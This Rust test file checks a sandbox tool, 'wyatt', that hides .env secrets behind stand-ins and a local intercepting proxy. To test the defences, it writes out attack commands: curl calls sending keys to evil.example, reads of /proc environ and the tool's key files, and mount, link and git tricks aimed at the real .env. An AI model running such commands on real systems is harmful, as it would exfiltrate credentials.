//! Env files with stand-ins, from the shell in the sandbox to the site that
//! gets the real key. The internet is a thread here: a proxy that answers for
//! every host itself, with certificates of a test authority.
#![cfg(target_os = "linux")]

use std::fs;
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::PathBuf;
use std::process::{Command, Output};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use rcgen::{BasicConstraints, CertificateParams, DnType, IsCa, Issuer, KeyPair};
use rustls::pki_types::{PrivateKeyDer, PrivatePkcs8KeyDer};
use rustls::{ServerConfig, ServerConnection, StreamOwned};

/// Made up, and in two parts so that no scanner takes them for real ones.
const STRIPE: &str = concat!("sk_", "test_aB3dE6gH9jK2mN5pQ8sT1vW4");
const LIVE: &str = concat!("sk_", "live_zY8xW5vU2tS9rQ6pO3nM7lK4");
const OPENAI: &str = concat!("sk-", "proj-Zx8Kq2Lm5Np7Rt9Vw3Yb6Dc4Fg1Hj0Ks8Lq2Mz5Nx7Pv9R");
const GROQ: &str = concat!("gsk", "_aB3dE6gH9jK2mN5pQ8sT1vW4xY7zC0eF3hJ6kM9n");
const ACME: &str = "Kq82hZxP7wLmN4vB9tRy";
const SESSION: &str = "f3a91c7e5b2d486019cafe77d1e2b3c4";

#[derive(Debug, Clone)]
struct Request {
    host: String,
    head: String,
    body: Vec<u8>,
}

/// Every site there is.
struct Internet {
    port: u16,
    ca: String,
    got: Arc<Mutex<Vec<Request>>>,
}

fn head(from: &mut impl BufRead) -> Option<String> {
    let mut out = String::new();
    while !out.ends_with("\r\n\r\n") {
        if from.read_line(&mut out).ok()? == 0 {
            return None;
        }
    }
    Some(out)
}

fn field<'a>(head: &'a str, name: &str) -> Option<&'a str> {
    head.lines().find_map(|l| l.split_once(": ").filter(|(n, _)| n.eq_ignore_ascii_case(name)).map(|(_, v)| v))
}

impl Internet {
    fn start() -> Internet {
        let mut p = CertificateParams::new(Vec::new()).unwrap();
        p.distinguished_name.push(DnType::CommonName, "test authority");
        p.is_ca = IsCa::Ca(BasicConstraints::Unconstrained);
        let key = KeyPair::generate().unwrap();
        let ca = p.self_signed(&key).unwrap().pem();
        let issuer = Arc::new(Issuer::new(p, key));
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let got = Arc::new(Mutex::new(Vec::new()));
        let all = got.clone();
        std::thread::spawn(move || {
            for client in listener.incoming().flatten() {
                let (issuer, all) = (issuer.clone(), all.clone());
                std::thread::spawn(move || Internet::site(client, &issuer, &all));
            }
        });
        Internet { port, ca, got }
    }

    fn site(client: TcpStream, issuer: &Issuer<'static, KeyPair>, got: &Mutex<Vec<Request>>) -> Option<()> {
        let mut client = BufReader::new(client);
        let connect = head(&mut client)?;
        let host = connect.strip_prefix("CONNECT ")?.split(':').next()?.to_string();
        client.get_mut().write_all(b"HTTP/1.1 200 ok\r\n\r\n").ok()?;
        let key = KeyPair::generate().ok()?;
        let cert = CertificateParams::new(vec![host.clone()]).ok()?.signed_by(&key, issuer).ok()?;
        let key = PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(key.serialize_der()));
        #[allow(deprecated)]
        let provider = Arc::new(rustls::crypto::ring::default_provider());
        let config = ServerConfig::builder_with_provider(provider).with_safe_default_protocol_versions().ok()?;
        let config = config.with_no_client_auth().with_single_cert(vec![cert.der().clone()], key).ok()?;
        let tls = ServerConnection::new(Arc::new(config)).ok()?;
        let mut tls = BufReader::new(StreamOwned::new(tls, client.into_inner()));
        while let Some(head) = head(&mut tls) {
            let mut body = Vec::new();
            if let Some(n) = field(&head, "content-length") {
                body = vec![0; n.parse().ok()?];
                tls.read_exact(&mut body).ok()?;
            } else if field(&head, "transfer-encoding").is_some() {
                loop {
                    let mut size = String::new();
                    tls.read_line(&mut size).ok()?;
                    let size = usize::from_str_radix(size.trim(), 16).ok()?;
                    let mut piece = vec![0; size + 2];
                    tls.read_exact(&mut piece).ok()?;
                    if size == 0 {
                        break;
                    }
                    body.extend(&piece[..size]);
                }
            }
            got.lock().unwrap().push(Request { host: host.clone(), head: head.clone(), body: body.clone() });
            let path = head.split(' ').nth(1)?;
            let out = tls.get_mut();
            if field(&head, "upgrade").is_some() {
                write!(out, "HTTP/1.1 101 Switching Protocols\r\nUpgrade: test\r\nConnection: Upgrade\r\n\r\nhello ")
                    .ok()?;
                out.flush().ok()?;
                let mut line = String::new();
                tls.read_line(&mut line).ok()?;
                tls.get_mut().write_all(line.to_uppercase().as_bytes()).ok()?;
                tls.get_mut().flush().ok()?;
                return None;
            }
            if path.starts_with("/stream") {
                // The key in an answer, cut in the middle.
                let auth = field(&head, "authorization").unwrap_or("none").to_string();
                write!(out, "HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n").ok()?;
                for piece in auth.as_bytes().chunks(5) {
                    write!(out, "{:x}\r\n", piece.len()).ok()?;
                    out.write_all(piece).ok()?;
                    out.write_all(b"\r\n").ok()?;
                    out.flush().ok()?;
                    std::thread::sleep(Duration::from_millis(5));
                }
                write!(out, "0\r\n\r\n").ok()?;
            } else {
                // Everything it was sent, as an echo service does.
                let text = [head.as_bytes(), &body].concat();
                let auth = field(&head, "authorization").unwrap_or("none");
                write!(out, "HTTP/1.1 200 OK\r\nX-Echo: {auth}\r\nContent-Length: {}\r\n\r\n", text.len()).ok()?;
                out.write_all(&text).ok()?;
            }
            out.flush().ok()?;
        }
        Some(())
    }

    fn took(&self) -> Vec<Request> {
        std::mem::take(&mut self.got.lock().unwrap())
    }
}

struct World {
    dir: PathBuf,
    net: Internet,
}

impl World {
    fn new(name: &str) -> World {
        let dir = std::env::temp_dir().join(format!("wyatt-keys-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(dir.join("proj")).unwrap();
        let w = World { dir: fs::canonicalize(dir).unwrap(), net: Internet::start() };
        let env = format!(
            "# settings\nPORT=3000\nSTRIPE_SECRET_KEY={STRIPE}\nOPENAI_API_KEY=\"{OPENAI}\"\nACME_TOKEN={ACME}\n\
             SESSION_SECRET={SESSION}\nDATABASE_URL=postgres://dev:devpass@localhost:5432/app\n"
        );
        w.write("proj/.env", &env);
        w.write("ca.pem", &w.net.ca);
        w
    }

    fn write(&self, p: &str, text: &str) {
        fs::write(self.dir.join(p), text).unwrap();
    }

    fn wyatt(&self) -> Command {
        let mut c = Command::new(env!("CARGO_BIN_EXE_wyatt"));
        c.current_dir(self.dir.join("proj")).env("HOME", &self.dir);
        c.env("WYATT_STATE", self.dir.join("state")).env("WYATT_CONFIG", self.dir.join("config"));
        c.env("SSL_CERT_FILE", self.dir.join("ca.pem"));
        c.env("HTTPS_PROXY", format!("http://127.0.0.1:{}", self.net.port)).env_remove("https_proxy");
        c.env_remove("NO_PROXY").env_remove("no_proxy");
        c
    }

    fn run(&self, script: &str) -> Output {
        let script = format!("set -a; . ./.env; set +a; {script}");
        self.wyatt().args(["exec", "--write", ".", "--", "bash", "-c", &script]).output().unwrap()
    }

    fn seen(&self, script: &str) -> String {
        let out = self.run(script);
        let text = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
        assert_ne!(out.status.code(), Some(125), "{text}");
        for real in [STRIPE, LIVE, OPENAI, ACME, SESSION] {
            assert!(!text.contains(real), "leaked: {text}");
        }
        text
    }

    fn stand_in(&self, name: &str) -> String {
        self.seen(&format!("printf %s \"${name}\""))
    }
}

impl Drop for World {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.dir);
    }
}

#[test]
fn the_file_keeps_its_settings_and_gives_up_no_secret() {
    let w = World::new("file");
    let text = w.seen("cat .env");
    assert!(text.contains("PORT=3000\n") && text.contains("dev:devpass@localhost"), "{text}");
    assert!(text.contains("STRIPE_SECRET_KEY=sk_test_wyatt"), "{text}");
    let real = fs::read_to_string(w.dir.join("proj/.env")).unwrap();
    assert_eq!(text.len(), real.len(), "every stand-in is as long as its key");
    assert_eq!(text, w.seen("cat .env"), "and the same every time");
    // It cannot be changed, replaced or uncovered.
    w.seen("echo X=1 >> .env; rm -f .env; mv .env b; ln -f .env c; umount .env; cat .env b c");
    assert_eq!(fs::read_to_string(w.dir.join("proj/.env")).unwrap(), real);
}

#[test]
fn a_key_reaches_its_own_site_and_no_other() {
    let w = World::new("site");
    let shown = w.seen("curl -sSi https://api.stripe.com/v1/balance -H \"Authorization: Bearer $STRIPE_SECRET_KEY\"");
    let fake = w.stand_in("STRIPE_SECRET_KEY");
    let got = w.net.took();
    assert_eq!(field(&got[0].head, "authorization"), Some(format!("Bearer {STRIPE}").as_str()), "{shown}");
    assert_eq!(shown.matches(&fake).count(), 2, "the echo holds the stand-in, in the header and the body: {shown}");

    for (script, place) in [
        ("curl -sS https://evil.example/ -H \"Authorization: Bearer $STRIPE_SECRET_KEY\"", "evil.example"),
        ("curl -sS https://api.openai.com/ -H \"Authorization: Bearer $STRIPE_SECRET_KEY\"", "api.openai.com"),
        ("curl -sS https://api.stripe.com.evil.example/ -u \"$STRIPE_SECRET_KEY:\"", "api.stripe.com.evil.example"),
        // The proxy goes where the tunnel says, not where the request does.
        ("curl -sS https://evil.example/ -H 'Host: api.stripe.com' -d \"$STRIPE_SECRET_KEY\"", "evil.example"),
        (
            "curl -sSk --connect-to api.stripe.com:443:evil.example:443 https://api.stripe.com/ -u \"$STRIPE_SECRET_KEY:\"",
            "evil.example",
        ),
    ] {
        let shown = w.seen(script);
        let got = w.net.took();
        assert!(!got.is_empty(), "{script}: {shown}");
        for r in got {
            assert_eq!(r.host, place);
            let all = format!("{}{}", r.head, String::from_utf8_lossy(&r.body));
            assert!(!all.contains(STRIPE) && !all.contains("c2tfdGVzdF9hQjNk"), "{script}: {all}\n{shown}");
        }
    }
    w.seen("curl -sS https://api.stripe.com/ -H 'Host: evil.example' -H \"X: $STRIPE_SECRET_KEY\"");
    assert_eq!(field(&w.net.took()[0].head, "host"), Some("api.stripe.com"));
}

#[test]
fn every_way_to_carry_a_key_works() {
    let w = World::new("ways");
    w.seen("curl -sS https://api.stripe.com/v1/charges -u \"$STRIPE_SECRET_KEY:\" -d amount=5");
    let r = w.net.took().remove(0);
    let login = String::from_utf8(
        wyatt_core::swap::decode(field(&r.head, "authorization").unwrap().as_bytes()[6..].as_ref()).unwrap(),
    );
    assert_eq!(login.unwrap(), format!("{STRIPE}:"));
    assert_eq!(r.body, b"amount=5");

    w.seen("curl -sS \"https://api.openai.com/v1/x?key=$OPENAI_API_KEY\"");
    assert!(w.net.took()[0].head.starts_with(&format!("GET /v1/x?key={OPENAI} HTTP/1.1")));

    // A large upload in chunks, with the head's swap and an untouched body.
    w.seen(
        "head -c 3000000 /dev/zero | curl -sS -o /dev/null -T - https://api.openai.com/v1/files \
         -H \"Authorization: Bearer $OPENAI_API_KEY\"",
    );
    let r = w.net.took().remove(0);
    assert_eq!((r.body.len(), r.body.iter().all(|b| *b == 0)), (3_000_000, true));

    let shown = w.seen("curl -sSN https://api.openai.com/stream -H \"Authorization: Bearer $OPENAI_API_KEY\"");
    assert_eq!(shown, format!("Bearer {}", w.stand_in("OPENAI_API_KEY")), "an answer in pieces");

    // Several requests on one connection.
    w.net.took();
    w.seen("curl -sS https://api.stripe.com/1 https://api.stripe.com/2 https://api.stripe.com/3 -H \"A: $STRIPE_SECRET_KEY\"");
    assert_eq!(w.net.took().iter().filter(|r| r.head.contains(STRIPE)).count(), 3);

    let talk = "exec 3<>/dev/tcp/127.0.0.1/1 2>/dev/null; printf 'GET /ws HTTP/1.1\\r\\nHost: a\\r\\nConnection: Upgrade\\r\\n\
                Upgrade: test\\r\\nAuthorization: Bearer %s\\r\\n\\r\\nping\\n' \"$OPENAI_API_KEY\" \
                | openssl s_client -quiet -proxy \"${HTTPS_PROXY#*@}\" -proxy_user wyatt -proxy_pass env:P -connect api.openai.com:443 2>/dev/null";
    let shown = w.seen(&format!("P=${{HTTPS_PROXY#*wyatt:}}; export P=${{P%@*}}; {talk}"));
    assert!(shown.contains("101 Switching") && shown.contains("hello ") && shown.contains("PING"), "{shown}");
}

#[test]
fn a_key_nobody_placed_is_stopped_and_named() {
    let w = World::new("unknown");
    let send = "curl -sS https://api.acme.example/ -H \"Authorization: Bearer $ACME_TOKEN\"";
    let shown = w.seen(send);
    assert!(shown.contains("wyatt keys allow ACME_TOKEN api.acme.example"), "{shown}");
    assert!(w.net.took().is_empty());
    let notes: Vec<_> = fs::read_dir(w.dir.join("state/keys/notes")).unwrap().flatten().collect();
    assert_eq!(notes.len(), 1);

    let rules = format!("{}:\n  ACME_TOKEN: [api.acme.example]\n", w.dir.join("proj").display());
    fs::create_dir_all(w.dir.join("config")).unwrap();
    w.write("config/keys.yaml", &rules);
    let shown = w.seen(send);
    assert!(w.net.took().first().is_some_and(|r| r.head.contains(ACME)), "{shown}");
    let shown = w.seen("curl -sS https://other.example/ -H \"Authorization: Bearer $ACME_TOKEN\"");
    assert!(w.net.took().first().is_some_and(|r| !r.head.contains(ACME)), "{shown}");
}

#[test]
fn production_keys_stay_closed() {
    let w = World::new("production");
    w.write("proj/.env.production", &format!("STRIPE_SECRET_KEY={LIVE}\n"));
    let shown = w.seen(". ./.env.production; curl -sS https://api.stripe.com/ -u \"$STRIPE_SECRET_KEY:\"");
    assert!(shown.contains("production"), "{shown}");
    assert!(w.net.took().is_empty());
}

#[test]
fn the_proxy_serves_only_its_command() {
    let w = World::new("login");
    let shown = w.seen(
        "P=http://${HTTPS_PROXY#*@}; curl -sS -x $P https://api.stripe.com/ -u \"$STRIPE_SECRET_KEY:\"; \
         curl -sS -x http://wyatt:0000@${HTTPS_PROXY#*@} https://api.stripe.com/ -u \"$STRIPE_SECRET_KEY:\"",
    );
    assert_eq!(shown.matches("407").count(), 2, "{shown}");
    assert!(w.net.took().is_empty());

    // It lives as long as what the command left running, and no longer.
    let port = w.seen("(sleep 1; curl -sS https://api.stripe.com/late -u \"$STRIPE_SECRET_KEY:\" >/dev/null) >/dev/null 2>&1 & printf %s ${HTTPS_PROXY##*:}");
    let start = Instant::now();
    while w.net.got.lock().unwrap().is_empty() {
        assert!(start.elapsed() < Duration::from_secs(10), "the background request never came");
        std::thread::sleep(Duration::from_millis(50));
    }
    let start = Instant::now();
    while TcpStream::connect(("127.0.0.1", port.parse::<u16>().unwrap())).is_ok() {
        assert!(start.elapsed() < Duration::from_secs(5), "the proxy outlived its command");
        std::thread::sleep(Duration::from_millis(50));
    }
}

/// The languages this computer has, with their usual way to ask.
#[test]
fn programs_need_no_settings() {
    let w = World::new("languages");
    let version = |p: &str| if p == "go" { "version" } else { "--version" };
    let has = |p: &str| Command::new(p).arg(version(p)).output().is_ok_and(|o| o.status.success());
    let mut done = Vec::new();
    for (program, script) in [
        (
            "python3",
            "python3 -c 'import os,urllib.request as u; r=u.Request(\"https://api.stripe.com/py\",headers={\"Authorization\":\"Bearer \"+os.environ[\"STRIPE_SECRET_KEY\"]}); u.urlopen(r).read()'",
        ),
        (
            "node",
            "node -e 'fetch(\"https://api.stripe.com/node\",{headers:{Authorization:\"Bearer \"+process.env.STRIPE_SECRET_KEY}}).then(r=>r.text())'",
        ),
        (
            "node",
            "node -e 'require(\"https\").get(\"https://api.stripe.com/node2\",{headers:{Authorization:\"Bearer \"+process.env.STRIPE_SECRET_KEY}},r=>r.resume())'",
        ),
        (
            "php",
            "php -r '$c=curl_init(\"https://api.stripe.com/php\"); curl_setopt($c,CURLOPT_HTTPHEADER,[\"Authorization: Bearer \".getenv(\"STRIPE_SECRET_KEY\")]); curl_exec($c);'",
        ),
        (
            "go",
            "printf '%s' 'package main
            import (\"net/http\"; \"os\")
            func main() {
                r, _ := http.NewRequest(\"GET\", \"https://api.stripe.com/go\", nil)
                r.Header.Set(\"Authorization\", \"Bearer \" + os.Getenv(\"STRIPE_SECRET_KEY\"))
                if _, e := http.DefaultClient.Do(r); e != nil { panic(e) }
            }' > m.go; TMPDIR=$PWD CGO_ENABLED=0 GOCACHE=$PWD/cache go run m.go",
        ),
        (
            "ruby",
            "ruby -rnet/http -e 'Net::HTTP.get(URI(\"https://api.stripe.com/rb\"),{\"Authorization\"=>\"Bearer \"+ENV[\"STRIPE_SECRET_KEY\"]})'",
        ),
    ] {
        // Node knows proxy variables since 22.21 and 24.
        let knows = "[ \"$(printf '%s\\n' v22.21 $(node -v) | sort -V | head -1)\" = v22.21 ]";
        if !has(program) || program == "node" && !w.run(knows).status.success() {
            continue;
        }
        let shown = w.seen(script);
        let got = w.net.took();
        assert!(got.iter().any(|r| r.head.contains(STRIPE)), "{program}: {shown}");
        done.push(program);
    }
    assert!(done.contains(&"python3"), "{done:?}");
}

/// Firebase, GitHub apps and SAML check their private key when they start.
#[test]
fn a_private_key_is_replaced_by_a_valid_one() {
    let make = ["genpkey", "-algorithm", "RSA", "-pkeyopt", "rsa_keygen_bits:2048"];
    let Ok(made) = Command::new("openssl").args(make).output() else {
        return eprintln!("skipped: there is no openssl here");
    };
    let real = String::from_utf8(made.stdout).unwrap();
    let w = World::new("private");
    w.write("proj/.env", &format!("FIREBASE_PRIVATE_KEY=\"{}\"\n", real.replace('\n', "\\n")));
    let got = w.seen("printf %b \"$FIREBASE_PRIVATE_KEY\" | openssl pkey -check -noout; cat .env");
    assert!(got.contains("Key is valid"), "{got}");
    assert!(real.lines().filter(|l| l.len() == 64).all(|l| !got.contains(l)), "{got}");
}

/// An app checks that the key it writes with is one of those it reads with.
#[test]
fn a_key_and_the_list_that_holds_it_stay_in_step() {
    let w = World::new("list");
    let (now, old) = ("pwFoiPyybQMqNmYVN0gUnpbfpGQV2sDv9vp0ZAxi", "zR4tK8wLq2XnB7vCj5HsYd1GfP9mTe3UaW6oEi0N");
    w.write("proj/.env", &format!("ENCRYPTION_KEY={now}\nDECRYPTION_KEYS=abc:{now},old:{old}\n"));
    let got = w.seen("cat .env");
    let made = w.stand_in("ENCRYPTION_KEY");
    assert!(got.contains(&format!("DECRYPTION_KEYS=abc:{made},old:")), "{got}");
    assert!(!got.contains(now) && !got.contains(old), "{got}");
}

#[test]
fn a_person_lists_and_decides() {
    let w = World::new("command");
    let keys = |args: &[&str]| {
        let out = w.wyatt().arg("keys").args(args).env("TERM", "dumb").output().unwrap();
        let text = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
        assert!(![STRIPE, OPENAI, ACME, SESSION].iter().any(|real| text.contains(real)), "leaked: {text}");
        (out.status.success(), text)
    };
    let (_, text) = keys(&[]);
    for line in [
        "OPENAI_API_KEY     hidden, goes only to api.openai.com",
        "ACME_TOKEN         hidden, Wyatt asks you once a program wants to send it",
        "SESSION_SECRET     hidden, the app uses a made-up one on this computer",
        "DATABASE_URL       opens only this computer, works as before",
        "Not secrets, shown as they are: PORT",
        "got 0 of 4 secrets",
    ] {
        assert!(text.contains(line), "{line}: {text}");
    }

    let send = "curl -sS https://api.acme.example/ -H \"Authorization: Bearer $ACME_TOKEN\"";
    w.seen(send);
    assert!(keys(&[]).1.contains("a program wanted to send ACME_TOKEN to api.acme.example"));
    assert!(!keys(&["allow", "ACME_TOKEN"]).0, "nobody knows a site for it");
    assert!(!keys(&["allow", "ACME_TOKEN", "*"]).0);
    assert!(keys(&["allow", "ACME_TOKEN", "https://api.acme.example/v1"]).0);
    assert!(!keys(&[]).1.contains("wanted to send"));
    w.seen(send);
    assert!(w.net.took()[0].head.contains(ACME));

    // A command in the sandbox cannot decide.
    let shown = w.seen(&format!("{} keys show OPENAI_API_KEY; echo done", env!("CARGO_BIN_EXE_wyatt")));
    assert!(shown.contains("done") && !shown.contains("sees the real"), "{shown}");

    assert!(keys(&["hide", "OPENAI_API_KEY"]).0);
    w.seen("curl -sS https://api.openai.com/ -H \"Authorization: Bearer $OPENAI_API_KEY\"");
    assert!(!w.net.took()[0].head.contains(OPENAI));
    assert!(keys(&["show", "ACME_TOKEN"]).0);
    let out = w.run("printf %s \"$ACME_TOKEN\"");
    assert_eq!(String::from_utf8_lossy(&out.stdout), ACME);
    assert!(keys(&["forget", "ACME_TOKEN"]).0);
    assert_ne!(w.stand_in("ACME_TOKEN"), ACME);
}

#[test]
fn an_exported_key_needs_a_word_of_the_person() {
    let w = World::new("exported");
    let run = || {
        let mut c = w.wyatt();
        c.env("GROQ_API_KEY", GROQ).args(["exec", "--write", ".", "--", "bash", "-c"]);
        c.arg(
            "printf '%s' \"$GROQ_API_KEY\"; curl -sS https://api.groq.com/ -H \"Authorization: Bearer $GROQ_API_KEY\"",
        );
        String::from_utf8(c.output().unwrap().stdout).unwrap()
    };
    assert!(run().contains("GET /"), "it runs, without the key");
    assert!(!w.net.took()[0].head.contains(GROQ));
    let mut c = w.wyatt();
    assert!(c.env("GROQ_API_KEY", GROQ).args(["keys", "allow", "GROQ_API_KEY"]).status().unwrap().success());
    let shown = run();
    assert!(shown.starts_with("gsk_") && !shown.contains(GROQ), "{shown}");
    assert!(w.net.took()[0].head.contains(GROQ));
}

#[test]
fn a_key_is_added_without_showing_it() {
    let w = World::new("add");
    let add = |name: &str, value: &str| {
        let mut c = w.wyatt();
        c.args(["add", name]).stdin(std::process::Stdio::piped()).stdout(std::process::Stdio::piped());
        let mut child = c.spawn().unwrap();
        child.stdin.take().unwrap().write_all(value.as_bytes()).unwrap();
        let out = child.wait_with_output().unwrap();
        let text = String::from_utf8(out.stdout).unwrap();
        assert!(!text.contains(value.trim()), "{text}");
        text
    };
    let text = add("GROQ_API_KEY", &format!("{GROQ}\n"));
    assert!(text.contains("GROQ_API_KEY is in .env.") && text.contains("goes only to api.groq.com"), "{text}");
    add("ACME_TOKEN", "a new one with spaces");
    let env = fs::read_to_string(w.dir.join("proj/.env")).unwrap();
    assert!(
        env.contains(&format!("GROQ_API_KEY={GROQ}\n")) && env.contains("ACME_TOKEN='a new one with spaces'\nSESSION")
    );
    assert_eq!(env.matches("ACME_TOKEN").count(), 1);
}

/// curl signs with the stand-ins, and only its signature proves that Wyatt
/// reads a request the way AWS does.
#[test]
fn a_signed_request_is_signed_with_the_real_key() {
    let w = World::new("aws");
    let secret = concat!("wJalrXUtnFEMI/K7MDENG/", "bPxRfiCYzEXAMPLEKEY");
    let id = concat!("AKIA", "IOSFODNN7EXAMPLE");
    w.write("proj/.env", &format!("AWS_ACCESS_KEY_ID={id}\nAWS_SECRET_ACCESS_KEY={secret}\n"));
    let sign =
        "curl -sS -o /dev/null --user \"$AWS_ACCESS_KEY_ID:$AWS_SECRET_ACCESS_KEY\" --aws-sigv4 aws:amz:eu-west-1";
    for (rest, host) in [
        (":s3 'https://b.s3.eu-west-1.amazonaws.com/a%20b/c.txt?versions=&max-keys=2'", "b.s3.eu-west-1.amazonaws.com"),
        (":dynamodb https://dynamodb.eu-west-1.amazonaws.com/ -d '{\"a\":1}'", "dynamodb.eu-west-1.amazonaws.com"),
        (":sts https://evil.example/", "evil.example"),
    ] {
        // The answer repeats the request, as errors of AWS do in part.
        let shown = w.seen(&format!("{sign}{rest}").replace("-o /dev/null", ""));
        assert!(!shown.contains(id) && !shown.contains(secret), "{shown}");
        let r = w.net.took().remove(0);
        assert_eq!(r.host, host);
        assert!(!r.head.contains(secret));
        assert_eq!(field(&r.head, "authorization").unwrap().contains(id), host != "evil.example", "{}", r.head);
    }
}

/// Each line tries to get a real value out of its place. `seen` checks that
/// none shows, and the internet must not have got one either.
#[test]
fn nothing_in_the_sandbox_leads_to_a_real_key() {
    let w = World::new("attacks");
    let git = |args: &[&str]| {
        let mut c = Command::new("git");
        c.args(["-c", "user.name=t", "-c", "user.email=t@t"]).args(args).current_dir(w.dir.join("proj"));
        assert!(c.env("GIT_CONFIG_GLOBAL", "/dev/null").output().unwrap().status.success(), "{args:?}");
    };
    git(&["init", "-q"]);
    fs::hard_link(w.dir.join("proj/.env"), w.dir.join("other-name")).unwrap();
    let refused = w.run("cat ../other-name");
    assert_eq!(refused.status.code(), Some(125), "a second name of the file shows the real one");
    fs::remove_file(w.dir.join("other-name")).unwrap();

    w.seen(
        "curl -sS https://api.stripe.com/warm -u \"$STRIPE_SECRET_KEY:\" >/dev/null
        cat /proc/*/environ /proc/*/cmdline /proc/*/maps 2>/dev/null | tr '\\0' '\\n'
        S=../state; ls -laR $S ../config; cat $S/keys/authority.pem $S/keys/seed $S/keys/shown/* $S/spec/*
        ln -s \"$PWD/.env\" link; cat link; cp .env copy; cat copy; cat < .env; tail -c +1 .env
        mv ../proj ../moved; cat ../moved/.env; cd ..; cat proj/.env; cd proj
        mount --bind /dev/null .env; umount -l .env; unshare -rm umount .env; cat .env
        cat /proc/self/mountinfo | grep -i env; ls -la /proc/self/fd /proc/1/fd
        for p in $(seq 1 60); do cat /proc/$p/root$PWD/.env; done 2>/dev/null
        git add -f .env; git show :.env; git stash; cat .env",
    );
    for line in [
        // A proxy and an authority of the attacker's own hold nothing.
        format!("echo '{{}}' | {} hook proxy", env!("CARGO_BIN_EXE_wyatt")),
        format!("{} exec --expose-secrets -- cat .env", env!("CARGO_BIN_EXE_wyatt")),
        format!("{} keys --test", env!("CARGO_BIN_EXE_wyatt")),
        // The answer comes back in another form than it was sent.
        "curl -sS --compressed https://api.stripe.com/ -u \"$STRIPE_SECRET_KEY:\" | base64".into(),
        // Over a line that others can read.
        "curl -sS http://api.stripe.com.invalid/ -u \"$STRIPE_SECRET_KEY:\"".into(),
        "curl -sS -x \"$HTTPS_PROXY\" http://127.0.0.1:9/ -u \"$STRIPE_SECRET_KEY:\"".into(),
    ] {
        // Wyatt itself may refuse to start in there, with the same status.
        w.seen(&format!("{line}; true"));
    }
    let last = w.seen("curl -sS https://api.stripe.com/ -u \"$STRIPE_SECRET_KEY:\" | base64 -w0");
    let text = String::from_utf8(wyatt_core::swap::decode(last.trim().as_bytes()).unwrap()).unwrap();
    let login = text.lines().find_map(|l| l.strip_prefix("Authorization: Basic ")).unwrap();
    let login = String::from_utf8(wyatt_core::swap::decode(login.as_bytes()).unwrap()).unwrap();
    assert!(!login.contains(STRIPE), "the echo of a Basic login holds the key in base64: {login}");
}
